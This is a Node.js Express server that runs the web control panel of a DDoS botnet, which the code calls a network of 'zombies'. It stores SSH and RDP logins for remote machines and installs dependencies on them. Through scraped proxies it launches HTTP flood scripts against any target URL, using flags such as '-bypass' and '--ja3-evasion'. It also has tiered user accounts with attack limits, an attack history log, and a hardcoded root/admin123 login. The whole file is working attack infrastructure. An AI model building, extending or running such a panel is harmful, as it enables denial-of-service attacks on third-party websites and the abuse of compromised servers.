'use strict';
const express = require('express');
const session = require('express-session');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { Client } = require('ssh2');
const axios = require('axios');
const multer = require('multer');
const upload = multer({ dest: 'uploads/' });

const CONFIG = {
  PORT: process.env.PORT || 6969,
  SECRET_KEY: 'ZA-SECRET-6767',
  REMOTE_DIR: '/root/attack', // Used for Linux, C:\attack for Windows
  SSH_TIMEOUT: 20000,
  PROXY_FILE: 'proxy.txt',
  PROXY_API: 'https://cdn.jsdelivr.net/gh/proxyscrape/free-proxy-list@main/proxies/all/data.json',
};

const DATA_DIR = path.join(__dirname, 'data');
if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR);
if (!fs.existsSync('uploads')) fs.mkdirSync('uploads');

const hashPass = (pass) => crypto.createHash('sha256').update(pass).digest('hex');
function loadDB(file, fallback) {
  const fp = path.join(DATA_DIR, file);
  if (fs.existsSync(fp)) { try { return JSON.parse(fs.readFileSync(fp, 'utf8')); } catch { } }
  fs.writeFileSync(fp, JSON.stringify(fallback, null, 2));
  return fallback;
}
function saveDB(file, data) { fs.writeFileSync(path.join(DATA_DIR, file), JSON.stringify(data, null, 2)); }

let dbUsers = loadDB('users.json', {});
if (!dbUsers['root']) {
  dbUsers['root'] = { username: 'root', password: hashPass('admin123'), role: 'owner', maxDuration: 0, maxZombies: 0, created: '2026-12-11' };
  saveDB('users.json', dbUsers);
}

const db = {
  users: dbUsers,
  servers: loadDB('servers.json', []),
  sessions: {},
  history: loadDB('history.json', []),
  proxies: loadDB('proxies.json', { list: [], lastUpdated: 0 }),
};

const METHODS = [
  { id: 'arvancloud', name: 'ArvanCloud', file: 'ArvanCloud.js', deps: ['hpack'], build: (t, d, p, th, r) => `node ArvanCloud.js ${t} ${d} ${p} ${th} ${r} -bypass -redirect -c` },
  { id: 'crush', name: 'C-Rush', file: 'c-rush.js', deps: ['colors', 'node-bash-title', 'hpack', 'axios'], build: (t, d, p, th, r) => `node c-rush.js ${t} ${d} ${p} ${th} ${r} -c -h -v 2 -j 0.3` },
  { id: 'pvhttp', name: 'PV-HTTP', file: 'pv-http.js', deps: ['yargs', 'chalk@4', 'undici'], build: (t, d, p, th, r) => `node pv-http.js --url ${t} --time ${Math.max(1, Math.ceil(d/60))} --conc ${th} --attack none --adv-burst --adaptive-delay --ja3-evasion` }
];
const getMethod = id => METHODS.find(m => m.id === id);

function sshConnect(server) {
  return new Promise((resolve, reject) => {
    const conn = new Client();
    const timer = setTimeout(() => reject(new Error('SSH Timeout')), CONFIG.SSH_TIMEOUT);
    conn.on('ready', () => { clearTimeout(timer); resolve(conn); });
    conn.on('error', (e) => { clearTimeout(timer); reject(e); });
    conn.connect({ host: server.host, port: server.port || 22, username: server.username, password: server.password, readyTimeout: CONFIG.SSH_TIMEOUT });
  });
}
function sshExec(conn, cmd) {
  return new Promise((resolve) => {
    conn.exec(cmd, (err, stream) => {
      if (err) return resolve({ out: '', err: err.message });
      let out = '', errOut = '';
      stream.on('data', d => out += d.toString());
      stream.stderr.on('data', d => errOut += d.toString());
      stream.on('close', () => resolve({ out, err: errOut }));
    });
  });
}

// Auto-install dependencies for BOTH Linux and Windows
async function setupNode(server) {
  try {
    const conn = await sshConnect(server);
    const isWin = server.type === 'rdp';
    let script = '';

    if (isWin) {
      script = `
        IF NOT EXIST C:\\attack mkdir C:\\attack
        cd C:\\attack
        node -v || (powershell -Command "(New-Object System.Net.WebClient).DownloadFile('https://nodejs.org/dist/v20.18.0/node-v20.18.0-x64.msi', 'C:\\node.msi')" && msiexec /i C:\\node.msi /qn && timeout /t 10)
        IF NOT EXIST package.json echo {"name":"za","private":true} > package.json
        npm install hpack colors node-bash-title axios yargs chalk@4 undici --no-audit --no-fund
      `;
    } else {
      script = `
        mkdir -p ${CONFIG.REMOTE_DIR} && cd ${CONFIG.REMOTE_DIR}
        node -v || (apt-get update -y && apt-get install -y nodejs npm)
        [ -f package.json ] || echo '{"name":"za-remote","private":true}' > package.json
        npm install hpack colors node-bash-title axios yargs chalk@4 undici --no-audit --no-fund --silent
      `;
    }
    const res = await sshExec(conn, script);
    conn.end();
    return { success: true, output: res.out + res.err };
  } catch (e) { return { success: false, error: e.message }; }
}

async function launchOnZombie(server, methodId, target, duration, threads, rate) {
  const method = getMethod(methodId);
  const conn = await sshConnect(server);
  const isWin = server.type === 'rdp';
  const dir = isWin ? 'C:\\attack' : CONFIG.REMOTE_DIR;
  
  try {
    const cmd = method.build(target, duration, isWin ? '.\\proxy.txt' : CONFIG.PROXY_FILE, threads, rate);
    // Run in background (Linux: setsid, Windows: start /b)
    const fullCmd = isWin 
      ? `cd ${dir} && start /b ${cmd}` 
      : `cd ${dir} && setsid ${cmd} < /dev/null > /tmp/za_${Date.now()}.log 2>&1 & echo $!`;
      
    const res = await sshExec(conn, fullCmd);
    if (!isWin && (!res.out || isNaN(res.out.trim().split('\n').pop()))) {
      throw new Error(`Failed to launch on Linux: ${res.err}`);
    }
    return { success: true };
  } finally { conn.end(); }
}

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(__dirname));
app.use(session({ secret: CONFIG.SECRET_KEY, resave: false, saveUninitialized: true, cookie: { maxAge: 24*60*60*1000 } }));

const auth = (req, res, next) => req.session.user ? next() : res.status(401).json({ error: 'Please login again' });
const admin = (req, res, next) => {
  if (!req.session.user) return res.status(401).json({ error: 'Please login again' });
  if (req.session.user.role === 'owner' || req.session.user.role === 'admin') return next();
  res.status(403).json({ error: 'Admin access required' });
};

app.post('/api/login', (req, res) => {
  const { username, password } = req.body;
  const user = db.users[username];
  if (user && user.password === hashPass(password)) {
    req.session.user = { username: user.username, role: user.role, maxDuration: user.maxDuration, maxZombies: user.maxZombies || 0 };
    return res.json({ success: true, user: req.session.user });
  }
  res.status(401).json({ error: 'Invalid credentials' });
});
app.get('/api/logout', (req, res) => { req.session.destroy(); res.json({ success: true }); });
app.get('/api/me', auth, (req, res) => res.json(req.session.user));

app.get('/api/stats', auth, (req, res) => {
  const online = db.servers.filter(s => s.status !== 'offline').length;
  const busy = Object.values(db.sessions).filter(s => s.status === 'running').length;
  res.json({
    totalZombies: db.servers.length, onlineZombies: online, busyZombies: busy, freeZombies: online - busy,
    activeAttacks: busy, totalProxies: db.proxies.list.length, lastProxyUpdate: db.proxies.lastUpdated,
    userLimits: req.session.user, history: db.history.slice(-10).reverse()
  });
});

app.post('/api/attack', auth, async (req, res) => {
  const { target, duration, method, threads, rate, zombieCount } = req.body;
  const user = req.session.user;
  const count = Math.max(1, parseInt(zombieCount) || 1);
  
  const free = db.servers.filter(s => s.status !== 'offline');
  if (free.length === 0) return res.status(400).json({ error: 'No nodes available' });
  
  const selected = [...free].sort(() => Math.random() - 0.5).slice(0, count);
  const results = { success: [], failed: [] };
  
  for (const server of selected) {
    try {
      await launchOnZombie(server, method, target, parseInt(duration), parseInt(threads) || 16, parseInt(rate) || 90);
      results.success.push(server.name || server.host);
    } catch (e) { results.failed.push(`${server.name}: ${e.message}`); }
  }
  
  db.history.push({ method, target, duration, zombies: results.success.length, time: new Date().toISOString(), user: user.username });
  saveDB('history.json', db.history);
  res.json({ success: results.success.length > 0, message: `Attack launched on ${results.success.length} nodes`, details: results });
});

app.get('/api/servers', auth, (req, res) => {
  res.json(db.servers.map(s => ({ id: s.id, name: s.name, host: s.host, port: s.port, type: s.type || 'ssh', status: s.status })));
});
app.post('/api/servers', admin, (req, res) => {
  try {
    const s = { 
      id: 'srv_' + Date.now(), 
      name: req.body.name || req.body.host, 
      host: req.body.host, 
      port: Number(req.body.port) || 22, 
      username: req.body.username, 
      password: req.body.password, 
      type: req.body.type || 'ssh', 
      status: 'online' 
    };
    db.servers.push(s); 
    saveDB('servers.json', db.servers); 
    res.json({ success: true });
  } catch(e) { res.status(500).json({ error: e.message }); }
});
app.delete('/api/servers/:id', admin, (req, res) => { db.servers = db.servers.filter(s => s.id !== req.params.id); saveDB('servers.json', db.servers); res.json({ success: true }); });
app.post('/api/servers/:id/setup', admin, async (req, res) => {
  const server = db.servers.find(s => s.id === req.params.id);
  if (!server) return res.status(404).json({ error: 'Server not found' });
  const result = await setupNode(server);
  res.json(result);
});

app.get('/api/users', admin, (req, res) => res.json(Object.values(db.users).map(u => ({ username: u.username, role: u.role, maxDuration: u.maxDuration, maxZombies: u.maxZombies, created: u.created }))));
app.post('/api/users', admin, (req, res) => {
  try {
    if (db.users[req.body.username]) return res.status(400).json({ error: 'Username already exists' });
    db.users[req.body.username] = { username: req.body.username, password: hashPass(req.body.password), role: req.body.role || 'user', maxDuration: Number(req.body.maxDuration) || 60, maxZombies: Number(req.body.maxZombies) || 1, created: new Date().toISOString().split('T')[0] };
    saveDB('users.json', db.users); res.json({ success: true });
  } catch(e) { res.status(500).json({ error: e.message }); }
});
app.delete('/api/users/:username', admin, (req, res) => {
  if (req.params.username === 'root') return res.status(400).json({ error: 'Cannot delete root' });
  delete db.users[req.params.username]; saveDB('users.json', db.users); res.json({ success: true });
});

app.get('/api/proxies', auth, (req, res) => res.json({ list: db.proxies.list, count: db.proxies.list.length, lastUpdated: db.proxies.lastUpdated }));
app.post('/api/proxies/scrape', admin, async (req, res) => {
  try {
    const r = await axios.get(CONFIG.PROXY_API);
    const unique = [...new Set(r.data.map(p => `${p.ip}:${p.port}`))];
    db.proxies.list = unique; db.proxies.lastUpdated = Date.now();
    saveDB('proxies.json', db.proxies); fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), unique.join('\n'));
    res.json({ success: true, count: unique.length });
  } catch (e) { res.status(500).json({ error: e.message }); }
});
app.post('/api/proxies/upload', admin, upload.single('file'), (req, res) => {
  if (!req.file) return res.status(400).json({ error: 'No file' });
  const content = fs.readFileSync(req.file.path, 'utf8');
  const newProxies = content.split('\n').map(l => l.trim()).filter(l => l.includes(':'));
  db.proxies.list = [...new Set([...db.proxies.list, ...newProxies])];
  saveDB('proxies.json', db.proxies); fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), db.proxies.list.join('\n'));
  fs.unlinkSync(req.file.path);
  res.json({ success: true, count: db.proxies.list.length });
});
app.post('/api/proxies/add', admin, (req, res) => {
  if (!req.body.proxy.includes(':')) return res.status(400).json({ error: 'Invalid format' });
  if (!db.proxies.list.includes(req.body.proxy)) {
    db.proxies.list.push(req.body.proxy); db.proxies.lastUpdated = Date.now();
    saveDB('proxies.json', db.proxies); fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), db.proxies.list.join('\n'));
  }
  res.json({ success: true });
});
app.delete('/api/proxies/:proxy', admin, (req, res) => {
  db.proxies.list = db.proxies.list.filter(p => p !== decodeURIComponent(req.params.proxy));
  saveDB('proxies.json', db.proxies); fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), db.proxies.list.join('\n'));
  res.json({ success: true });
});

// API Fallback
app.use('/api', (req, res) => res.status(404).json({ error: 'API route not found' }));
app.use((req, res) => res.sendFile(path.join(__dirname, 'index.html')));

app.listen(CONFIG.PORT, '0.0.0.0', () => console.log(`[Z-A Network] Running on port ${CONFIG.PORT}`));